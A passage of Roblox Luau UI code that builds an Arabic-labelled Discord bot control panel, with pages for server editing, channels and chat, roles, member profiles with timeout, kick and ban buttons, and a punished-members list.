WorkspaceArea.Size = UDim2.new(1, -16, 1, -44)
WorkspaceArea.Position = UDim2.new(0, 8, 0, 40)
WorkspaceArea.BackgroundTransparency = 1
WorkspaceArea.ZIndex = 3
WorkspaceArea.Parent = MainContent

local BotMainPage = Instance.new("Frame")
BotMainPage.Size = UDim2.new(1, 0, 1, 0)
BotMainPage.BackgroundTransparency = 1
BotMainPage.Visible = false
BotMainPage.ZIndex = 3
BotMainPage.Parent = WorkspaceArea

local CenterCard = createInnerCard(BotMainPage, UDim2.new(0, 380, 0, 200), UDim2.new(0.5, -190, 0.5, -118), 4)
CenterCard.Name = "CenterCard"

local AvatarImage = Instance.new("ImageLabel")
AvatarImage.Name = "BotAvatar"
AvatarImage.Size = UDim2.new(0, 74, 0, 74)
AvatarImage.Position = UDim2.new(0, 14, 0.5, -37)
AvatarImage.BackgroundColor3 = Color3.fromRGB(52, 52, 58)
AvatarImage.BorderSizePixel = 0
AvatarImage.Image = ""
AvatarImage.ZIndex = 5
AvatarImage.Parent = CenterCard

local AvatarCorner = Instance.new("UICorner")
AvatarCorner.CornerRadius = UDim.new(0, 12)
AvatarCorner.Parent = AvatarImage

applySpinningStroke(AvatarImage, 2, false)

local InfoHolder = Instance.new("ScrollingFrame")
InfoHolder.Name = "BotInfoHolder"
InfoHolder.Size = UDim2.new(1, -106, 1, -16)
InfoHolder.Position = UDim2.new(0, 98, 0, 8)
InfoHolder.BackgroundTransparency = 1
InfoHolder.BorderSizePixel = 0
InfoHolder.ScrollBarThickness = 3
InfoHolder.ScrollBarImageColor3 = Color3.fromRGB(240, 240, 245)
InfoHolder.CanvasSize = UDim2.new(0, 0, 0, 0)
InfoHolder.AutomaticCanvasSize = Enum.AutomaticSize.Y
InfoHolder.ZIndex = 5
InfoHolder.Parent = CenterCard

local InfoLayout = Instance.new("UIListLayout")
InfoLayout.Padding = UDim.new(0, 3)
InfoLayout.SortOrder = Enum.SortOrder.LayoutOrder
InfoLayout.Parent = InfoHolder

local LogoutBtn = Instance.new("TextButton")
LogoutBtn.Name = "LogoutBtn"
LogoutBtn.Size = UDim2.new(0, 180, 0, 36)
LogoutBtn.Position = UDim2.new(0.5, -90, 0.5, 92)
LogoutBtn.Text = "تسجيل خروج"
LogoutBtn.ZIndex = 5
LogoutBtn.Parent = BotMainPage
styleButton(LogoutBtn, Color3.fromRGB(78, 78, 86), 14)
attachRightMouseEmoji(LogoutBtn)

local ServerSelectPage = Instance.new("Frame")
ServerSelectPage.Size = UDim2.new(1, 0, 1, 0)
ServerSelectPage.BackgroundTransparency = 1
ServerSelectPage.Visible = false
ServerSelectPage.ZIndex = 3
ServerSelectPage.Parent = WorkspaceArea

local ServerListScroll = Instance.new("ScrollingFrame")
ServerListScroll.Size = UDim2.new(1, -12, 1, -12)
ServerListScroll.Position = UDim2.new(0, 6, 0, 6)
ServerListScroll.BackgroundColor3 = Color3.fromRGB(56, 56, 62)
ServerListScroll.BorderSizePixel = 0
ServerListScroll.ScrollBarThickness = 4
ServerListScroll.ScrollBarImageColor3 = Color3.fromRGB(240, 240, 245)
ServerListScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
ServerListScroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
ServerListScroll.ZIndex = 4
ServerListScroll.Parent = ServerSelectPage
applySpinningStroke(ServerListScroll, 1.5, false)

local ServerListCorner = Instance.new("UICorner")
ServerListCorner.CornerRadius = UDim.new(0, 12)
ServerListCorner.Parent = ServerListScroll

local ServerListLayout = Instance.new("UIListLayout")
ServerListLayout.Padding = UDim.new(0, 8)
ServerListLayout.SortOrder = Enum.SortOrder.LayoutOrder
ServerListLayout.Parent = ServerListScroll

local GuildControlPage = Instance.new("Frame")
GuildControlPage.Size = UDim2.new(1, 0, 1, 0)
GuildControlPage.BackgroundTransparency = 1
GuildControlPage.Visible = false
GuildControlPage.ZIndex = 3
GuildControlPage.Parent = WorkspaceArea

local GuildSubNav = Instance.new("ScrollingFrame")
GuildSubNav.Size = UDim2.new(1, 0, 0, 34)
GuildSubNav.Position = UDim2.new(0, 0, 0, 0)
GuildSubNav.BackgroundTransparency = 1
GuildSubNav.ScrollBarThickness = 2
GuildSubNav.CanvasSize = UDim2.new(0, 0, 0, 0)
GuildSubNav.AutomaticCanvasSize = Enum.AutomaticSize.X
GuildSubNav.ZIndex = 4
GuildSubNav.Parent = GuildControlPage

local GuildSubLayout = Instance.new("UIListLayout")
GuildSubLayout.FillDirection = Enum.FillDirection.Horizontal
GuildSubLayout.Padding = UDim.new(0, 8)
GuildSubLayout.SortOrder = Enum.SortOrder.LayoutOrder
GuildSubLayout.Parent = GuildSubNav

local GuildSubBody = Instance.new("Frame")
GuildSubBody.Size = UDim2.new(1, 0, 1, -40)
GuildSubBody.Position = UDim2.new(0, 0, 0, 40)
GuildSubBody.BackgroundTransparency = 1
GuildSubBody.ZIndex = 4
GuildSubBody.Parent = GuildControlPage

local EditServerTab = Instance.new("Frame")
EditServerTab.Size = UDim2.new(1, 0, 1, 0)
EditServerTab.BackgroundTransparency = 1
EditServerTab.Visible = false
EditServerTab.ZIndex = 5
EditServerTab.Parent = GuildSubBody

local EditServerCard = createInnerCard(EditServerTab, UDim2.new(1, -16, 1, -12), UDim2.new(0, 8, 0, 6), 5)

local NewGuildNameBox = Instance.new("TextBox")
NewGuildNameBox.Size = UDim2.new(1, -24, 0, 38)
NewGuildNameBox.Position = UDim2.new(0, 12, 0, 18)
NewGuildNameBox.ZIndex = 6
NewGuildNameBox.Parent = EditServerCard
styleBox(NewGuildNameBox, "اسم السيرفر الجديد")

local NewGuildIconUrlBox = Instance.new("TextBox")
NewGuildIconUrlBox.Size = UDim2.new(1, -24, 0, 38)
NewGuildIconUrlBox.Position = UDim2.new(0, 12, 0, 68)
NewGuildIconUrlBox.ZIndex = 6
NewGuildIconUrlBox.Parent = EditServerCard
styleBox(NewGuildIconUrlBox, "رابط صورة السيرفر (URL)")

local SaveGuildEditBtn = Instance.new("TextButton")
SaveGuildEditBtn.Name = "SaveGuildEditBtn"
SaveGuildEditBtn.Size = UDim2.new(0, 190, 0, 38)
SaveGuildEditBtn.Position = UDim2.new(0.5, -95, 0, 122)
SaveGuildEditBtn.Text = "حفظ تعديل السيرفر"
SaveGuildEditBtn.ZIndex = 6
SaveGuildEditBtn.Parent = EditServerCard
styleButton(SaveGuildEditBtn, Color3.fromRGB(78, 78, 86), 13)
attachRightMouseEmoji(SaveGuildEditBtn)

local EditServerStatus = Instance.new("TextLabel")
EditServerStatus.Size = UDim2.new(1, -24, 0, 28)
EditServerStatus.Position = UDim2.new(0, 12, 0, 170)
EditServerStatus.BackgroundTransparency = 1
EditServerStatus.Text = ""
EditServerStatus.TextColor3 = Color3.fromRGB(255, 255, 255)
EditServerStatus.TextSize = 13
EditServerStatus.Font = Enum.Font.GothamBold
EditServerStatus.ZIndex = 6
EditServerStatus.Parent = EditServerCard
applySpinningStroke(EditServerStatus, 1.2, true)

local ChannelsViewTab = Instance.new("Frame")
ChannelsViewTab.Size = UDim2.new(1, 0, 1, 0)
ChannelsViewTab.BackgroundTransparency = 1
ChannelsViewTab.Visible = false
ChannelsViewTab.ZIndex = 5
ChannelsViewTab.Parent = GuildSubBody

local ChannelSidebar = Instance.new("ScrollingFrame")
ChannelSidebar.Size = UDim2.new(0, 175, 1, -8)
ChannelSidebar.Position = UDim2.new(0, 4, 0, 4)
ChannelSidebar.BackgroundColor3 = Color3.fromRGB(56, 56, 62)
ChannelSidebar.BorderSizePixel = 0
ChannelSidebar.ScrollBarThickness = 3
ChannelSidebar.ScrollBarImageColor3 = Color3.fromRGB(240, 240, 245)
ChannelSidebar.CanvasSize = UDim2.new(0, 0, 0, 0)
ChannelSidebar.AutomaticCanvasSize = Enum.AutomaticSize.Y
ChannelSidebar.ZIndex = 6
ChannelSidebar.Parent = ChannelsViewTab
applySpinningStroke(ChannelSidebar, 1.5, false)
do
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 12)
	c.Parent = ChannelSidebar
end

local ChannelSidebarLayout = Instance.new("UIListLayout")
ChannelSidebarLayout.Padding = UDim.new(0, 5)
ChannelSidebarLayout.SortOrder = Enum.SortOrder.LayoutOrder
ChannelSidebarLayout.Parent = ChannelSidebar

local ChatPanel = createInnerCard(ChannelsViewTab, UDim2.new(1, -189, 1, -8), UDim2.new(0, 185, 0, 4), 6)

local ChatHeader = Instance.new("TextLabel")
ChatHeader.Size = UDim2.new(1, -16, 0, 24)
ChatHeader.Position = UDim2.new(0, 8, 0, 4)
ChatHeader.BackgroundTransparency = 1
ChatHeader.Text = "اختر روماً"
ChatHeader.TextColor3 = Color3.fromRGB(255, 255, 255)
ChatHeader.TextSize = 13
ChatHeader.Font = Enum.Font.GothamBold
ChatHeader.TextXAlignment = Enum.TextXAlignment.Left
ChatHeader.ZIndex = 7
ChatHeader.Parent = ChatPanel
applySpinningStroke(ChatHeader, 1.2, true)

local ChatMessagesScroll = Instance.new("ScrollingFrame")
ChatMessagesScroll.Size = UDim2.new(1, -14, 1, -72)
ChatMessagesScroll.Position = UDim2.new(0, 7, 0, 30)
ChatMessagesScroll.BackgroundColor3 = Color3.fromRGB(46, 46, 52)
ChatMessagesScroll.BorderSizePixel = 0
ChatMessagesScroll.ScrollBarThickness = 4
ChatMessagesScroll.ScrollBarImageColor3 = Color3.fromRGB(240, 240, 245)
ChatMessagesScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
ChatMessagesScroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
ChatMessagesScroll.ZIndex = 7
ChatMessagesScroll.Parent = ChatPanel
applySpinningStroke(ChatMessagesScroll, 1.5, false)
do
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 12)
	c.Parent = ChatMessagesScroll
end

local ChatMessagesLayout = Instance.new("UIListLayout")
ChatMessagesLayout.Padding = UDim.new(0, 6)
ChatMessagesLayout.SortOrder = Enum.SortOrder.LayoutOrder
ChatMessagesLayout.Parent = ChatMessagesScroll

local ChatInputBox = Instance.new("TextBox")
ChatInputBox.Size = UDim2.new(1, -84, 0, 32)
ChatInputBox.Position = UDim2.new(0, 7, 1, -38)
ChatInputBox.ZIndex = 7
ChatInputBox.Parent = ChatPanel
styleBox(ChatInputBox, "اكتب رسالة...")

local SendChatBtn = Instance.new("TextButton")
SendChatBtn.Name = "SendChatBtn"
SendChatBtn.Size = UDim2.new(0, 68, 0, 32)
SendChatBtn.Position = UDim2.new(1, -73, 1, -38)
SendChatBtn.Text = "إرسال"
SendChatBtn.ZIndex = 7
SendChatBtn.Parent = ChatPanel
styleButton(SendChatBtn, Color3.fromRGB(78, 78, 86), 12)
attachRightMouseEmoji(SendChatBtn)

local EditChannelsTab = Instance.new("Frame")
EditChannelsTab.Size = UDim2.new(1, 0, 1, 0)
EditChannelsTab.BackgroundTransparency = 1
EditChannelsTab.Visible = false
EditChannelsTab.ZIndex = 5
EditChannelsTab.Parent = GuildSubBody

local CreateChCard = createInnerCard(EditChannelsTab, UDim2.new(0, 290, 1, -8), UDim2.new(0, 4, 0, 4), 6)

local NewChNameBox = Instance.new("TextBox")
NewChNameBox.Size = UDim2.new(1, -16, 0, 32)
NewChNameBox.Position = UDim2.new(0, 8, 0, 8)
NewChNameBox.ZIndex = 7
NewChNameBox.Parent = CreateChCard
styleBox(NewChNameBox, "اسم الروم الجديد")

local PrivateChToggle = Instance.new("TextButton")
PrivateChToggle.Name = "PrivateChToggle"
PrivateChToggle.Size = UDim2.new(1, -16, 0, 28)
PrivateChToggle.Position = UDim2.new(0, 8, 0, 46)
PrivateChToggle.Text = "روم خاص: لا"
PrivateChToggle.ZIndex = 7
PrivateChToggle.Parent = CreateChCard
styleButton(PrivateChToggle, Color3.fromRGB(68, 68, 76), 12)
attachRightMouseEmoji(PrivateChToggle)

local SendMsgPermToggle = Instance.new("TextButton")
SendMsgPermToggle.Name = "SendMsgPermToggle"
SendMsgPermToggle.Size = UDim2.new(1, -16, 0, 28)
SendMsgPermToggle.Position = UDim2.new(0, 8, 0, 78)
SendMsgPermToggle.Text = "صلاحية الكتابة: مسموح"
SendMsgPermToggle.ZIndex = 7
SendMsgPermToggle.Parent = CreateChCard
styleButton(SendMsgPermToggle, Color3.fromRGB(68, 68, 76), 12)
attachRightMouseEmoji(SendMsgPermToggle)

local AttachPermToggle = Instance.new("TextButton")
AttachPermToggle.Name = "AttachPermToggle"
AttachPermToggle.Size = UDim2.new(1, -16, 0, 28)
AttachPermToggle.Position = UDim2.new(0, 8, 0, 110)
AttachPermToggle.Text = "صلاحية الصور والملفات: مسموح"
AttachPermToggle.ZIndex = 7
AttachPermToggle.Parent = CreateChCard
styleButton(AttachPermToggle, Color3.fromRGB(68, 68, 76), 12)
attachRightMouseEmoji(AttachPermToggle)

local EmbedPermToggle = Instance.new("TextButton")
EmbedPermToggle.Name = "EmbedPermToggle"
EmbedPermToggle.Size = UDim2.new(1, -16, 0, 28)
EmbedPermToggle.Position = UDim2.new(0, 8, 0, 142)
EmbedPermToggle.Text = "صلاحية الروابط والصور المضمنة: مسموح"
EmbedPermToggle.ZIndex = 7
EmbedPermToggle.Parent = CreateChCard
styleButton(EmbedPermToggle, Color3.fromRGB(68, 68, 76), 11)
attachRightMouseEmoji(EmbedPermToggle)

local CreateChSubmitBtn = Instance.new("TextButton")
CreateChSubmitBtn.Name = "CreateChSubmitBtn"
CreateChSubmitBtn.Size = UDim2.new(1, -16, 0, 32)
CreateChSubmitBtn.Position = UDim2.new(0, 8, 0, 176)
CreateChSubmitBtn.Text = "إنشاء الروم"
CreateChSubmitBtn.ZIndex = 7
CreateChSubmitBtn.Parent = CreateChCard
styleButton(CreateChSubmitBtn, Color3.fromRGB(84, 84, 92), 13)
attachRightMouseEmoji(CreateChSubmitBtn)

local EditChStatus = Instance.new("TextLabel")
EditChStatus.Size = UDim2.new(1, -16, 0, 20)
EditChStatus.Position = UDim2.new(0, 8, 1, -24)
EditChStatus.BackgroundTransparency = 1
EditChStatus.Text = ""
EditChStatus.TextColor3 = Color3.fromRGB(255, 255, 255)
EditChStatus.TextSize = 11
EditChStatus.Font = Enum.Font.GothamBold
EditChStatus.ZIndex = 7
EditChStatus.Parent = CreateChCard
applySpinningStroke(EditChStatus, 1.2, true)

local ManageChListScroll = Instance.new("ScrollingFrame")
ManageChListScroll.Size = UDim2.new(1, -304, 1, -8)
ManageChListScroll.Position = UDim2.new(0, 300, 0, 4)
ManageChListScroll.BackgroundColor3 = Color3.fromRGB(56, 56, 62)
ManageChListScroll.BorderSizePixel = 0
ManageChListScroll.ScrollBarThickness = 3
ManageChListScroll.ScrollBarImageColor3 = Color3.fromRGB(240, 240, 245)
ManageChListScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
ManageChListScroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
ManageChListScroll.ZIndex = 6
ManageChListScroll.Parent = EditChannelsTab
applySpinningStroke(ManageChListScroll, 1.5, false)
do
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 12)
	c.Parent = ManageChListScroll
end

local ManageChLayout = Instance.new("UIListLayout")
ManageChLayout.Padding = UDim.new(0, 6)
ManageChLayout.SortOrder = Enum.SortOrder.LayoutOrder
ManageChLayout.Parent = ManageChListScroll

local RolesViewTab = Instance.new("Frame")
RolesViewTab.Size = UDim2.new(1, 0, 1, 0)
RolesViewTab.BackgroundTransparency = 1
RolesViewTab.Visible = false
RolesViewTab.ZIndex = 5
RolesViewTab.Parent = GuildSubBody

local RolesListScroll = Instance.new("ScrollingFrame")
RolesListScroll.Size = UDim2.new(0, 270, 1, -8)
RolesListScroll.Position = UDim2.new(0, 4, 0, 4)
RolesListScroll.BackgroundColor3 = Color3.fromRGB(56, 56, 62)
RolesListScroll.BorderSizePixel = 0
RolesListScroll.ScrollBarThickness = 3
RolesListScroll.ScrollBarImageColor3 = Color3.fromRGB(240, 240, 245)
RolesListScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
RolesListScroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
RolesListScroll.ZIndex = 6
RolesListScroll.Parent = RolesViewTab
applySpinningStroke(RolesListScroll, 1.5, false)
do
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 12)
	c.Parent = RolesListScroll
end

local RolesListLayout = Instance.new("UIListLayout")
RolesListLayout.Padding = UDim.new(0, 6)
RolesListLayout.SortOrder = Enum.SortOrder.LayoutOrder
RolesListLayout.Parent = RolesListScroll

local RoleMembersCard = createInnerCard(RolesViewTab, UDim2.new(1, -284, 1, -8), UDim2.new(0, 280, 0, 4), 6)

local RoleMembersTitle = Instance.new("TextLabel")
RoleMembersTitle.Size = UDim2.new(1, -16, 0, 24)
RoleMembersTitle.Position = UDim2.new(0, 8, 0, 4)
RoleMembersTitle.BackgroundTransparency = 1
RoleMembersTitle.Text = "أعضاء الرول"
RoleMembersTitle.TextColor3 = Color3.fromRGB(255, 255, 255)
RoleMembersTitle.TextSize = 13
RoleMembersTitle.Font = Enum.Font.GothamBold
RoleMembersTitle.TextXAlignment = Enum.TextXAlignment.Left
RoleMembersTitle.ZIndex = 7
RoleMembersTitle.Parent = RoleMembersCard
applySpinningStroke(RoleMembersTitle, 1.2, true)

local RoleMembersScroll = Instance.new("ScrollingFrame")
RoleMembersScroll.Size = UDim2.new(1, -14, 1, -34)
RoleMembersScroll.Position = UDim2.new(0, 7, 0, 30)
RoleMembersScroll.BackgroundTransparency = 1
RoleMembersScroll.BorderSizePixel = 0
RoleMembersScroll.ScrollBarThickness = 3
RoleMembersScroll.ScrollBarImageColor3 = Color3.fromRGB(240, 240, 245)
RoleMembersScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
RoleMembersScroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
RoleMembersScroll.ZIndex = 7
RoleMembersScroll.Parent = RoleMembersCard

local RoleMembersLayout = Instance.new("UIListLayout")
RoleMembersLayout.Padding = UDim.new(0, 6)
RoleMembersLayout.SortOrder = Enum.SortOrder.LayoutOrder
RoleMembersLayout.Parent = RoleMembersScroll

local EditRolesTab = Instance.new("Frame")
EditRolesTab.Size = UDim2.new(1, 0, 1, 0)
EditRolesTab.BackgroundTransparency = 1
EditRolesTab.Visible = false
EditRolesTab.ZIndex = 5
EditRolesTab.Parent = GuildSubBody

local CreateRoleCard = createInnerCard(EditRolesTab, UDim2.new(0, 235, 1, -8), UDim2.new(0, 4, 0, 4), 6)

local NewRoleNameBox = Instance.new("TextBox")
NewRoleNameBox.Size = UDim2.new(1, -16, 0, 36)
NewRoleNameBox.Position = UDim2.new(0, 8, 0, 12)
NewRoleNameBox.ZIndex = 7
NewRoleNameBox.Parent = CreateRoleCard
styleBox(NewRoleNameBox, "اسم الرول الجديد")

local CreateRoleBtn = Instance.new("TextButton")
CreateRoleBtn.Name = "CreateRoleBtn"
CreateRoleBtn.Size = UDim2.new(1, -16, 0, 36)
CreateRoleBtn.Position = UDim2.new(0, 8, 0, 56)
CreateRoleBtn.Text = "إنشاء رول"
CreateRoleBtn.ZIndex = 7
CreateRoleBtn.Parent = CreateRoleCard
styleButton(CreateRoleBtn, Color3.fromRGB(78, 78, 86), 13)
attachRightMouseEmoji(CreateRoleBtn)

local EditRoleStatus = Instance.new("TextLabel")
EditRoleStatus.Size = UDim2.new(1, -16, 0, 50)
EditRoleStatus.Position = UDim2.new(0, 8, 0, 102)
EditRoleStatus.BackgroundTransparency = 1
EditRoleStatus.Text = ""
EditRoleStatus.TextColor3 = Color3.fromRGB(255, 255, 255)
EditRoleStatus.TextSize = 12
EditRoleStatus.TextWrapped = true
EditRoleStatus.Font = Enum.Font.GothamBold
EditRoleStatus.ZIndex = 7
EditRoleStatus.Parent = CreateRoleCard
applySpinningStroke(EditRoleStatus, 1.2, true)

local EditRolesListScroll = Instance.new("ScrollingFrame")
EditRolesListScroll.Size = UDim2.new(0, 175, 1, -8)
EditRolesListScroll.Position = UDim2.new(0, 244, 0, 4)
EditRolesListScroll.BackgroundColor3 = Color3.fromRGB(56, 56, 62)
EditRolesListScroll.BorderSizePixel = 0
EditRolesListScroll.ScrollBarThickness = 3
EditRolesListScroll.ScrollBarImageColor3 = Color3.fromRGB(240, 240, 245)
EditRolesListScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
EditRolesListScroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
EditRolesListScroll.ZIndex = 6
EditRolesListScroll.Parent = EditRolesTab
applySpinningStroke(EditRolesListScroll, 1.5, false)
do
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 12)
	c.Parent = EditRolesListScroll
end

local EditRolesListLayout = Instance.new("UIListLayout")
EditRolesListLayout.Padding = UDim.new(0, 5)
EditRolesListLayout.SortOrder = Enum.SortOrder.LayoutOrder
EditRolesListLayout.Parent = EditRolesListScroll

local RoleRemoveMembersCard = createInnerCard(EditRolesTab, UDim2.new(1, -429, 1, -8), UDim2.new(0, 424, 0, 4), 6)

local RoleRemoveTitle = Instance.new("TextLabel")
RoleRemoveTitle.Size = UDim2.new(1, -12, 0, 22)
RoleRemoveTitle.Position = UDim2.new(0, 6, 0, 4)
RoleRemoveTitle.BackgroundTransparency = 1
RoleRemoveTitle.Text = "إزالة عضو من الرول"
RoleRemoveTitle.TextColor3 = Color3.fromRGB(255, 255, 255)
RoleRemoveTitle.TextSize = 12
RoleRemoveTitle.Font = Enum.Font.GothamBold
RoleRemoveTitle.ZIndex = 7
RoleRemoveTitle.Parent = RoleRemoveMembersCard
applySpinningStroke(RoleRemoveTitle, 1.2, true)

local RoleRemoveScroll = Instance.new("ScrollingFrame")
RoleRemoveScroll.Size = UDim2.new(1, -10, 1, -30)
RoleRemoveScroll.Position = UDim2.new(0, 5, 0, 26)
RoleRemoveScroll.BackgroundTransparency = 1
RoleRemoveScroll.BorderSizePixel = 0
RoleRemoveScroll.ScrollBarThickness = 3
RoleRemoveScroll.ScrollBarImageColor3 = Color3.fromRGB(240, 240, 245)
RoleRemoveScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
RoleRemoveScroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
RoleRemoveScroll.ZIndex = 7
RoleRemoveScroll.Parent = RoleRemoveMembersCard

local RoleRemoveLayout = Instance.new("UIListLayout")
RoleRemoveLayout.Padding = UDim.new(0, 5)
RoleRemoveLayout.SortOrder = Enum.SortOrder.LayoutOrder
RoleRemoveLayout.Parent = RoleRemoveScroll

local MembersTab = Instance.new("Frame")
MembersTab.Size = UDim2.new(1, 0, 1, 0)
MembersTab.BackgroundTransparency = 1
MembersTab.Visible = false
MembersTab.ZIndex = 5
MembersTab.Parent = GuildSubBody

local MemberSearchBox = Instance.new("TextBox")
MemberSearchBox.Size = UDim2.new(1, -12, 0, 32)
MemberSearchBox.Position = UDim2.new(0, 6, 0, 2)
MemberSearchBox.ZIndex = 6
MemberSearchBox.Parent = MembersTab
styleBox(MemberSearchBox, "بحث عن عضو (الاسم، اليوزر، الاختصار، ID)...")

local MembersListScroll = Instance.new("ScrollingFrame")
MembersListScroll.Size = UDim2.new(0, 285, 1, -40)
MembersListScroll.Position = UDim2.new(0, 6, 0, 38)
MembersListScroll.BackgroundColor3 = Color3.fromRGB(56, 56, 62)
MembersListScroll.BorderSizePixel = 0
MembersListScroll.ScrollBarThickness = 3
MembersListScroll.ScrollBarImageColor3 = Color3.fromRGB(240, 240, 245)
MembersListScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
MembersListScroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
MembersListScroll.ZIndex = 6
MembersListScroll.Parent = MembersTab
applySpinningStroke(MembersListScroll, 1.5, false)
do
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 12)
	c.Parent = MembersListScroll
end

local MembersListLayout = Instance.new("UIListLayout")
MembersListLayout.Padding = UDim.new(0, 6)
MembersListLayout.SortOrder = Enum.SortOrder.LayoutOrder
MembersListLayout.Parent = MembersListScroll

local MemberProfileCard = createInnerCard(MembersTab, UDim2.new(1, -301, 1, -40), UDim2.new(0, 296, 0, 38), 6)

local ProfileAvatar = Instance.new("ImageLabel")
ProfileAvatar.Size = UDim2.new(0, 54, 0, 54)
ProfileAvatar.Position = UDim2.new(0, 8, 0, 8)
ProfileAvatar.BackgroundColor3 = Color3.fromRGB(52, 52, 58)
ProfileAvatar.BorderSizePixel = 0
ProfileAvatar.ZIndex = 7
ProfileAvatar.Parent = MemberProfileCard
applySpinningStroke(ProfileAvatar, 1.6, false)
do
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(1, 0)
	c.Parent = ProfileAvatar
end

local ProfileNameLabel = Instance.new("TextLabel")
ProfileNameLabel.Size = UDim2.new(1, -70, 0, 20)
ProfileNameLabel.Position = UDim2.new(0, 68, 0, 8)
ProfileNameLabel.BackgroundTransparency = 1
ProfileNameLabel.Text = "اختر عضواً"
ProfileNameLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
ProfileNameLabel.TextSize = 13
ProfileNameLabel.Font = Enum.Font.GothamBold
ProfileNameLabel.TextXAlignment = Enum.TextXAlignment.Left
ProfileNameLabel.TextTruncate = Enum.TextTruncate.AtEnd
ProfileNameLabel.ZIndex = 7
ProfileNameLabel.Parent = MemberProfileCard
applySpinningStroke(ProfileNameLabel, 1.2, true)

local ProfileSubLabel = Instance.new("TextLabel")
ProfileSubLabel.Size = UDim2.new(1, -70, 0, 34)
ProfileSubLabel.Position = UDim2.new(0, 68, 0, 28)
ProfileSubLabel.BackgroundTransparency = 1
ProfileSubLabel.Text = ""
ProfileSubLabel.TextColor3 = Color3.fromRGB(242, 242, 246)
ProfileSubLabel.TextSize = 11
ProfileSubLabel.TextWrapped = true
ProfileSubLabel.Font = Enum.Font.GothamMedium
ProfileSubLabel.TextXAlignment = Enum.TextXAlignment.Left
ProfileSubLabel.ZIndex = 7
ProfileSubLabel.Parent = MemberProfileCard
applySpinningStroke(ProfileSubLabel, 1.2, true)

local ProfileConnectionsLabel = Instance.new("TextLabel")
ProfileConnectionsLabel.Size = UDim2.new(1, -16, 0, 38)
ProfileConnectionsLabel.Position = UDim2.new(0, 8, 0, 66)
ProfileConnectionsLabel.BackgroundTransparency = 1
ProfileConnectionsLabel.Text = "الحسابات المرتبطة: -"
ProfileConnectionsLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
ProfileConnectionsLabel.TextSize = 11
ProfileConnectionsLabel.TextWrapped = true
ProfileConnectionsLabel.Font = Enum.Font.GothamSemibold
ProfileConnectionsLabel.TextXAlignment = Enum.TextXAlignment.Left
ProfileConnectionsLabel.ZIndex = 7
ProfileConnectionsLabel.Parent = MemberProfileCard
applySpinningStroke(ProfileConnectionsLabel, 1.2, true)

local ActionDurationBox = Instance.new("TextBox")
ActionDurationBox.Size = UDim2.new(1, -16, 0, 26)
ActionDurationBox.Position = UDim2.new(0, 8, 0, 108)
ActionDurationBox.ZIndex = 7
ActionDurationBox.Parent = MemberProfileCard
styleBox(ActionDurationBox, "المدة مثال: 1s , 1h , 1d , 1w , 1y")

local TimeoutBtn = Instance.new("TextButton")
TimeoutBtn.Name = "TimeoutBtn"
TimeoutBtn.Size = UDim2.new(1, -16, 0, 26)
TimeoutBtn.Position = UDim2.new(0, 8, 0, 138)
TimeoutBtn.Text = "Timeout ⏰"
TimeoutBtn.ZIndex = 7
TimeoutBtn.Parent = MemberProfileCard
styleButton(TimeoutBtn, Color3.fromRGB(74, 74, 82), 12)
attachRightMouseEmoji(TimeoutBtn)

local KickBtn = Instance.new("TextButton")
KickBtn.Name = "KickBtn"
KickBtn.Size = UDim2.new(1, -16, 0, 26)
KickBtn.Position = UDim2.new(0, 8, 0, 168)
KickBtn.Text = "Kick 🚫"
KickBtn.ZIndex = 7
KickBtn.Parent = MemberProfileCard
styleButton(KickBtn, Color3.fromRGB(78, 78, 86), 12)
attachRightMouseEmoji(KickBtn)

local BanBtn = Instance.new("TextButton")
BanBtn.Name = "BanBtn"
BanBtn.Size = UDim2.new(1, -16, 0, 26)
BanBtn.Position = UDim2.new(0, 8, 0, 198)
BanBtn.Text = "Ban ⛔️"
BanBtn.ZIndex = 7
BanBtn.Parent = MemberProfileCard
styleButton(BanBtn, Color3.fromRGB(84, 84, 92), 12)
attachRightMouseEmoji(BanBtn)

local PunishedPage = Instance.new("Frame")
PunishedPage.Size = UDim2.new(1, 0, 1, 0)
PunishedPage.BackgroundTransparency = 1
PunishedPage.Visible = false
PunishedPage.ZIndex = 3
PunishedPage.Parent = WorkspaceArea

local PunishedCard = createInnerCard(PunishedPage, UDim2.new(1, -12, 1, -12), UDim2.new(0, 6, 0, 6), 4)

local PunishedScroll = Instance.new("ScrollingFrame")
PunishedScroll.Size = UDim2.new(1, -16, 1, -16)
PunishedScroll.Position = UDim2.new(0, 8, 0, 8)
PunishedScroll.BackgroundTransparency = 1
PunishedScroll.BorderSizePixel = 0
PunishedScroll.ScrollBarThickness = 4
PunishedScroll.ScrollBarImageColor3 = Color3.fromRGB(240, 240, 245)
PunishedScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
PunishedScroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
PunishedScroll.ZIndex = 5
PunishedScroll.Parent = PunishedCard

local PunishedLayout = Instance.new("UIListLayout")
PunishedLayout.Padding = UDim.new(0, 6)
PunishedLayout.SortOrder = Enum.SortOrder.LayoutOrder
PunishedLayout.Parent = PunishedScroll

local FetchServerPage = Instance.new("Frame")
FetchServerPage.Size = UDim2.new(1, 0, 1, 0)
FetchServerPage.BackgroundTransparency = 1
FetchServerPage.Visible = false
FetchServerPage.ZIndex = 3
FetchServerPage.Parent = WorkspaceArea

local FetchServerCard = Instance.new("Frame")
